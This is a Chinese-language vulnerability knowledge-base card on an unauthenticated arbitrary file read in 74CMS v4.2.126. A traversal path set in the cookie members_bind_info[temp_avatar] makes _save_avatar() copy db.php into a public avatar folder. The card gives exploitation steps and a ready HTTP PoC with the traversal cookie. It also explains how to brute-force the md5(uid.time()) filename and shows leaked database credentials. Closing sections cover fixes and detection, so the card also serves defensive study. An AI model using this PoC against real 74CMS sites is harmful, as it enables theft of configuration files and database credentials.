---
id: web-php-74cms-avatar-temp-cookie-traversal-copy-file-read
title: 74CMS v4.2.126 前台任意文件读取：Cookie members_bind_info[temp_avatar] 路径穿越进 _save_avatar() 的 copy()，把 db.php 复制为 data/upload/avatar/<yymmdd>/<md5(uid.time())>.jpg 后下载
type: scenario
domain: web
path: web/generic/file-inclusion
technique: 74cms-avatar-temp-cookie-traversal-copy-file-read
tags:
- php
- cms
- 74cms
- arbitrary-file-read
- path-traversal
- cookie
- copy
- avatar
- unauthenticated
- thinkphp
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
affected_versions: 74cms v4.2.126（原文标题；正文称不升级至最新版也可利用）
verification:
  verified_by: V1378
  verified_at: '2026-12-18T19:58:14+08:00'
  notes: 已对照原文与 11 张截图逐项核对：register() 的 reg_type=2/utype=2/org=bind/ucenter=bind 与 X-Requested-With 头、cookie members_bind_info[temp_avatar] 穿越进 _save_avatar 的 copy()、文件名 md5($uid.time()).jpg、第 802-844 行源码行号、db.php 内容与『非法图像文件』回显均一致；原文标题明确 v4.2.126 且称不升级到最新版也可利用，affected_versions 保留正确；dedup 复查无同链候选（related 为同 CMS SQL 注入与 v5.0.1 配置注入，不同链）；关联 3 张同 CMS 卡与 copy 源可控卡均存在。
url: /docs/web/generic/file-inclusion/web-php-74cms-avatar-temp-cookie-traversal-copy-file-read/
draft: false
kb_aliases:
- 74cms 任意文件读取
- 74cms 前台文件读取
- temp_avatar 路径穿越
- members_bind_info cookie 注入
- _save_avatar copy 任意文件读取
- 74cms 头像临时文件复制 读 db.php
---

## 一句话结论

74CMS（ThinkPHP 3.2.3 重构的骑士人才系统）前台 `Members::register()` 在 `POST reg_type=2&utype=2&org=bind&ucenter=bind` + 请求头 `X-Requested-With: XMLHttpRequest` 时，会用 Cookie `members_uc_info` 合并出可控的 `$data`（含 uid），并在 `org=bind && cookie('members_bind_info')` 时把 Cookie `members_bind_info['temp_avatar']` 原样传进 `_save_avatar($avatar,$uid)`：`$path = qscms_attach_path.'avatar/temp/'.$avatar` 没有任何 `../` 过滤，`copy($path, <可访问头像目录>/md5($uid.time()).jpg)` 把任意文件复制到公开目录，随后按 md5 文件名下载即可读任意文件（如 `Application/Common/Conf/db.php` 数据库账号口令）。

## 原理

- **入口与可控数据**：`Application/Home/Controller/MembersController.class.php::register()` 在 `IS_POST && IS_AJAX` 下处理注册；`POST ucenter=bind` 触发 `$uc_user = cookie('members_uc_info'); $data = array_merge($data, $uc_user);`——`$data['uid']` 等来自 Cookie，完全可控；`reg_type` 需为 2（1 会走进手机验证分支），`utype=2` 可跳过企业逻辑。
- **绑定分支 → _save_avatar**：`if ('bind' == I('post.org','','trim') && cookie('members_bind_info'))` 分支里 `$user_bind_info = object_to_array(cookie('members_bind_info')); $user_bind_info['uid'] = $data['uid']; $oauth = new \Common\qscmslib\oauth($user_bind_info['type']); ... $this->_save_avatar($user_bind_info['temp_avatar'], $data['uid']);`——`temp_avatar` 即攻击者 Cookie 里的路径。
- **`_save_avatar($avatar, $uid)` 的危险操作**（第 802-844 行）：
  - `$path = C('qscms_attach_path').'avatar/temp/'.$avatar;`（拼接，无穿越过滤）
  - `$save_avatar = C('qscms_attach_path').'avatar/'.date('ym/d');` 不存在则 `mkdir(...,0777,true)`
  - `$savePicName = md5($uid.time()).".jpg";` `$filename = $save_avatar.$savePicName;`
  - `copy($path, $filename);` —— 把 `$path` 指向的任意文件复制到 Web 可访问的头像目录
  - 之后 `$image->open($path)->thumb(...)->save(...)`、`setfield('avatars',...)`、`@unlink($path);`
- **路径计算**：`temp_avatar=../../../../Application/Common/Conf/db.php` → `data/upload/avatar/temp/../../../../Application/Common/Conf/db.php` 即站点根下 `Application/Common/Conf/db.php`（数据库配置文件，含 DB_USER/DB_PWD，如 root/root）。
- **回显/下载**：复制后的文件名 `md5($uid.time()).jpg` 只依赖已知 uid 和服务端时间（秒级），对时间窗口枚举 md5 即可拼出 URL：`/data/upload/avatar/<yymmdd>/<md5>.jpg`，GET 即得 `db.php` 原文（.jpg 扩展名由 Web 服务器作静态文件返回）。响应本身会报“非法图像文件”错误，但 copy 已先完成。
- **为什么成立**：`temp_avatar` 在 Cookie 中，不再经过 `I()` 过滤；`_save_avatar` 对拼接路径未做 basename/realpath 校验；输出目录又位于 Web 根下。

## 触发条件

- 目标为 74CMS v4.2.x（原文 4.2.126，TP3.2.3 版）；前台会员注册/第三方绑定接口开放。
- 请求需带 `X-Requested-With: XMLHttpRequest`（满足 IS_AJAX）且 POST `reg_type=2`、`utype=2`、`org=bind`、`ucenter=bind`。
- 能设 Cookie `members_bind_info`（含 temp_avatar/type）与 `members_uc_info`（含 uid/password/username）。
- Web 进程对 `Application/Common/Conf/db.php` 等目标文件有读权限；`data/upload/avatar/` 可写且可被 Web 访问。
- 知道（或可爆破）服务端秒级时间以计算 `md5(uid.time())` 文件名。

## 利用步骤

1. 确认 74CMS 版本与前台注册入口：`/index.php?m=Home&c=Members&a=register`。
2. 带 `X-Requested-With: XMLHttpRequest` 发起 POST：`reg_type=2&utype=2&org=bind&ucenter=bind`。
3. 设置 Cookie：`members_bind_info[type]=qq; members_bind_info[temp_avatar]=../../../../Application/Common/Conf/db.php; members_uc_info[password]=123456; members_uc_info[uid]=1; members_uc_info[username]=tttttt`。
4. 服务端 `_save_avatar` 将 db.php copy 到 `data/upload/avatar/<yymmdd>/<md5(uid.time())>.jpg`（响应为“非法图像文件”类错误，属正常）。
5. 在请求时间前后若干秒内枚举 `time()` 算 `md5(uid.time()).jpg`，GET `http://target/data/upload/avatar/<yymmdd>/<md5>.jpg` 下载；内容即 `<?php return array('DB_TYPE'=>...,'DB_USER'=>'root','DB_PWD'=>'root',...)`。
6. 用同样方式读其它可读文件（配置文件、其它源码含密钥等）→ 进一步登录后台/连库。

## PoC

```http
POST /index.php?m=Home&c=Members&a=register HTTP/1.1
Host: 74cms.test
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded
Cookie: members_bind_info[temp_avatar]=../../../../Application/Common/Conf/db.php; members_bind_info[type]=qq; members_uc_info[password]=123456; members_uc_info[uid]=1; members_uc_info[username]=tttttt;

reg_type=2&utype=2&org=bind&ucenter=bind
```

```text
# 随后按 md5(uid + time) 枚举文件名下载（原文小工具思路）：
http://target/data/upload/avatar/<yymmdd>/<md5(1 + 服务端秒级时间)>.jpg
# 回显示例（被复制的 db.php 内容）：
<?php return array ('DB_TYPE'=>'mysql','DB_HOST'=>'127.0.0.1','DB_NAME'=>'74cms','DB_USER'=>'root','DB_PWD'=>'root','DB_PORT'=>'0','DB_PREFIX'=>'qs_','DB_CHARSET'=>'utf8');
```

## 变体与关联

- 同 CMS 相关：[[web-generic-sqli-74cms-thinkphp-match-operator-against-quote-injection]]（同版本前台 SQL 注入，Cookie `members_uc_info`/`members_bind_info` 入口重叠）、[[web-php-74cms-admin-database-del-name-traversal-rmdirs]]（后台任意目录删除）、[[web-php-74cms-database-backup-date-counter-name-unauth-download]]（备份下载）。
- 变体：`temp_avatar` 也能读任意路径（如 `../../../../config.php`、其它目录源码）；`uid` 可任意选（影响 md5 输入，可设固定值便于枚举）。
- 边界：`_save_avatar` 末尾 `@unlink($path)` 在 image->open/thumb 成功后才会执行，非图片文件（如 db.php）会在缩略图阶段报错而不会删源文件——原文明确指出不能借此任意文件删除（但对真实图片路径是可删的）；若 `qscms_attach_path` 不是默认 `data/upload/`，穿越层数需按实际调整。
- 关联：[[web-php-copy-source-file-scheme-arbitrary-read]]（copy 源可控读任意文件的另一形态，file:// 包装器）。

## 检测与防御

- 修复：`_save_avatar` 对 `$avatar` 做 `basename()`/白名单（仅允许头像临时文件名，禁止 `../`）；`realpath()` 后校验前缀必须位于 `avatar/temp/`。
- 加固：`members_bind_info`/`members_uc_info` 等 Cookie 不应直接进入文件路径/敏感逻辑，服务端会话校验；上传/头像目录与配置目录分离，配置目录禁止 Web 访问；头像文件名可加随机数。
- 检测：`register` 请求携带 `members_bind_info[temp_avatar]` 含 `..`/`/`；`data/upload/avatar/` 下出现非图像内容的 .jpg 被访问；短时间对 avatar 目录的 md5 文件枚举请求（404/200 模式）。
